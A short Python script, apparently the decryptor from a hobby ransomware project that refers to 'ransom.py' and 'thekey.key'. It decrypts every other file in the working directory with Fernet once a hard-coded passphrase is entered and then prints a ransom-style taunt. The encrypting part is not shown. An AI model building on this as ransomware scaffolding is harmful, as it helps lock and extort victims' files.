#importing the file
import os
from cryptography.fernet import Fernet


files=[]
for file in os.listdir():
	if file == "ransom.py" or file == "thekey.key" or file == "decrypt.py":
		continue
	if os.path.isfile(file):
		files.append(file)
print(files)


with open("thekey.key","rb") as thekey:
	secret_key = thekey.read()

secret_phrase = "moyemoye"
user_phrase = input("Enter the secret phrase to unlock the file\n")

if secret_phrase == user_phrase:
	for file in files:
		with open(file,"rb") as thefile:
			contents = thefile.read()
		contents_decrypted = Fernet(secret_key).decrypt(contents)
		with open(file,"wb") as thefile:
			thefile.write(contents_decrypted)
	print("Your files are unlocked now! , be carefull next time")
else:
	print("Wrong secret phase")

